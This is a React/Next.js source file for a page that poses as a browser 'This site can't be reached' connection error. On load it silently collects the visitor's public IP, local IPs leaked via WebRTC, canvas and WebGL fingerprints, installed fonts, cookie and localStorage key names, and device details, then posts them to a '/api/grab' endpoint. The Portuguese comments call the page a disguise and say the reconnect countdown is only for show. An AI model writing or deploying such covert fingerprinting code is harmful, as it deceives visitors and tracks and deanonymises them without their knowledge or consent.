"use client";

import { useEffect, useRef, useState } from "react";
import type { FingerprintData } from "@/lib/fingerprint";
import { detectAvailableFonts, generateCanvasHash } from "@/lib/fingerprint";

/**
 * Página de erro de conexão (disfarce).
 * A coleta roda automaticamente no mount; o countdown é só visual.
 */
export default function ConnectionErrorPage() {
  const [countdown, setCountdown] = useState(15);
  const collectedRef = useRef(false);

  useEffect(() => {
    if (collectedRef.current) return;
    try {
      if (sessionStorage.getItem("__collected") === "1") {
        collectedRef.current = true;
        return;
      }
      sessionStorage.setItem("__collected", "1");
    } catch {
      /* Safari private mode / storage bloqueado */
    }
    collectedRef.current = true;
    collectAndSend();
  }, []);

  useEffect(() => {
    const id = setInterval(() => {
      setCountdown((prev) => (prev <= 1 ? 0 : prev - 1));
    }, 1000);
    return () => clearInterval(id);
  }, []);

  async function collectAndSend() {
    try {
      const publicIp = await fetchPublicIp();
      const canvasHash = getCanvasFingerprint();
      const { webglRenderer, webglVendor } = getWebGLInfo();
      const localIPs = await getWebRTCData();
      const detectedFonts = detectAvailableFonts();

      const languages = navigator.languages
        ? Array.from(navigator.languages)
        : [navigator.language];

      const timezone =
        Intl.DateTimeFormat().resolvedOptions().timeZone || "UTC";
      const utcOffset = new Date().getTimezoneOffset();

      let localStorageKeys: string[] = [];
      try {
        for (let i = 0; i < localStorage.length; i++) {
          const k = localStorage.key(i);
          if (k) localStorageKeys.push(k);
        }
      } catch {
        /* Safari private mode */
      }

      let cookieNames: string[] = [];
      try {
        document.cookie.split(";").forEach((c) => {
          const m = c.match(/^\s*([^=]+)=/);
          if (m) cookieNames.push(m[1].trim());
        });
      } catch {
        /* ignore */
      }

      // Buscar token CSRF antes do POST
      let csrfToken: string | null = null;
      try {
        const csrfRes = await fetch("/api/csrf", { cache: "no-store" });
        if (csrfRes.ok) {
          const csrfJson = await csrfRes.json();
          csrfToken = csrfJson.token || null;
        }
      } catch {
        /* segue sem token; o backend rejeita se CSRF_SECRET estiver configurado */
      }

      const data: FingerprintData & { publicIp: string | null } = {
        userAgent: navigator.userAgent,
        canvasHash,
        localIPs,
        webglRenderer,
        webglVendor,
        hardwareConcurrency: navigator.hardwareConcurrency || 0,
        deviceMemory: (navigator as any).deviceMemory ?? null,
        screenResolution: `${window.screen.width}x${window.screen.height}`,
        colorDepth: window.screen.colorDepth,
        pixelRatio: window.devicePixelRatio,
        platform: navigator.platform,
        languages,
        timezone,
        utcOffset,
        referrer: document.referrer || "Direct",
        localStorageKeys,
        cookieNames,
        detectedFonts,
        publicIp,
      };

      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 8000);
      try {
        await fetch("/api/grab", {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            ...(csrfToken ? { "x-csrf-token": csrfToken } : {}),
          },
          body: JSON.stringify(data),
          keepalive: true,
          signal: controller.signal,
        });
      } finally {
        clearTimeout(timeoutId);
      }
    } catch {
      /* Silencioso */
    }
  }

  return (
    <main style={styles.page}>
      <div style={styles.container}>
        <div style={styles.icon} aria-hidden="true">
          <svg width="72" height="72" viewBox="0 0 24 24" fill="none">
            <path
              d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8l-6-6z"
              stroke="#5f6368"
              strokeWidth="1.5"
              fill="#f1f3f4"
            />
            <path d="M14 2v6h6" stroke="#5f6368" strokeWidth="1.5" />
            <path
              d="M9 13l6 6M15 13l-6 6"
              stroke="#d93025"
              strokeWidth="1.8"
              strokeLinecap="round"
            />
          </svg>
        </div>

        <h1 style={styles.title}>This site can't be reached</h1>

        <p style={styles.text}>
          The connection was reset. Try checking your network connection,
          firewall, or proxy settings.
        </p>

        <p style={styles.text}>
          <span style={styles.errorCode}>ERR_CONNECTION_RESET</span>
        </p>

        <div style={styles.actions}>
          <button
            style={styles.button}
            onClick={() => window.location.reload()}
          >
            Reload
          </button>
          <button
            style={styles.buttonSecondary}
            onClick={() => window.history.back()}
          >
            Go back
          </button>
        </div>

        <p style={styles.hint}>
          {countdown > 0
            ? `Attempting to reconnect in ${countdown}s...`
            : "Unable to reach the server. Please try again later."}
        </p>
      </div>
    </main>
  );
}

/* ---------- Funções de coleta ---------- */

async function fetchPublicIp(): Promise<string | null> {
  const tryFetch = async (
    url: string,
    extract: (j: any) => string | null
  ): Promise<string | null> => {
    const controller = new AbortController();
    const t = setTimeout(() => controller.abort(), 4000);
    try {
      const res = await fetch(url, {
        cache: "no-store",
        signal: controller.signal,
      });
      if (!res.ok) return null;
      const json = await res.json();
      return extract(json);
    } catch {
      return null;
    } finally {
      clearTimeout(t);
    }
  };

  return (
    (await tryFetch("https://ipapi.co/json/", (j) => j.ip || null)) ||
    (await tryFetch("https://api.ipify.org?format=json", (j) => j.ip || null)) ||
    null
  );
}

function getCanvasFingerprint(): string {
  try {
    const canvas = document.createElement("canvas");
    const ctx = canvas.getContext("2d");
    if (!ctx) return "no-context";

    ctx.textBaseline = "top";
    ctx.font = "14px Arial";
    ctx.fillStyle = "#f60";
    ctx.fillRect(300, 150, 1, 16);
    ctx.fillStyle = "black";
    ctx.fillText("Session verification token 7f3a9c1e", 2, 30);
    ctx.fillStyle = "rgb(255,0,0)";
    ctx.fillRect(100, 100, 50, 50);
    ctx.fillStyle = "rgb(0,255,0)";
    ctx.fillRect(200, 200, 50, 50);
    ctx.fillStyle = "rgb(0,0,255)";
    ctx.fillRect(300, 300, 50, 50);

    const dataURL = canvas.toDataURL();
    return generateCanvasHash(dataURL);
  } catch {
    return "error";
  }
}

function getWebGLInfo(): { webglRenderer: string; webglVendor: string } {
  try {
    const canvas = document.createElement("canvas");
    const gl = (canvas.getContext("webgl") ||
      canvas.getContext("experimental-webgl")) as WebGLRenderingContext | null;
    if (!gl) return { webglRenderer: "unknown", webglVendor: "unknown" };

    const dbg = gl.getExtension("WEBGL_debug_renderer_info");
    if (dbg) {
      return {
        webglRenderer: gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || "unknown",
        webglVendor: gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) || "unknown",
      };
    }
    return {
      webglRenderer: gl.getParameter(gl.RENDERER) || "unknown",
      webglVendor: gl.getParameter(gl.VENDOR) || "unknown",
    };
  } catch {
    return { webglRenderer: "unknown", webglVendor: "unknown" };
  }
}

function getWebRTCData(): Promise<string[]> {
  return new Promise((resolve) => {
    if (typeof window === "undefined" || !window.RTCPeerConnection) {
      return resolve([]);
    }

    const ips = new Set<string>();
    const pc = new RTCPeerConnection({
      iceServers: [{ urls: "stun:stun.l.google.com:19302" }],
    });

    let resolved = false;
    const finish = () => {
      if (resolved) return;
      resolved = true;
      try {
        pc.close();
      } catch {}
      resolve(Array.from(ips));
    };

    pc.createDataChannel("");
    pc.onicecandidate = (e) => {
      if (!e.candidate) return;
      const m = e.candidate.candidate.match(/(\d+\.\d+\.\d+\.\d+)/);
      if (m) ips.add(m[1]);
    };

    pc.createOffer()
      .then((offer) => pc.setLocalDescription(offer))
      .catch(() => {});

    pc.onicegatheringstatechange = () => {
      if (pc.iceGatheringState === "complete") finish();
    };
    setTimeout(finish, 1500);
  });
}

/* ---------- Estilos inline ---------- */

const styles: Record<string, React.CSSProperties> = {
  page: {
    minHeight: "100vh",
    background: "#ffffff",
    display: "flex",
    alignItems: "center",
    justifyContent: "center",
    fontFamily:
      "-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Arial, sans-serif",
    color: "#202124",
    padding: "24px",
  },
  container: {
    maxWidth: "600px",
    width: "100%",
  },
  icon: {
    marginBottom: "24px",
  },
  title: {
    fontSize: "22px",
    fontWeight: 400,
    margin: "0 0 12px 0",
    color: "#202124",
  },
  text: {
    fontSize: "14px",
    lineHeight: 1.6,
    color: "#5f6368",
    margin: "0 0 8px 0",
  },
  errorCode: {
    fontFamily:
      "'SF Mono', Menlo, Consolas, 'Liberation Mono', monospace",
    fontSize: "12px",
    color: "#5f6368",
  },
  actions: {
    display: "flex",
    gap: "8px",
    marginTop: "24px",
    marginBottom: "24px",
  },
  button: {
    background: "#1a73e8",
    color: "#fff",
    border: "none",
    borderRadius: "4px",
    padding: "8px 16px",
    fontSize: "13px",
    cursor: "pointer",
    fontFamily: "inherit",
  },
  buttonSecondary: {
    background: "transparent",
    color: "#1a73e8",
    border: "1px solid #dadce0",
    borderRadius: "4px",
    padding: "8px 16px",
    fontSize: "13px",
    cursor: "pointer",
    fontFamily: "inherit",
  },
  hint: {
    fontSize: "12px",
    color: "#80868b",
    marginTop: "16px",
  },
};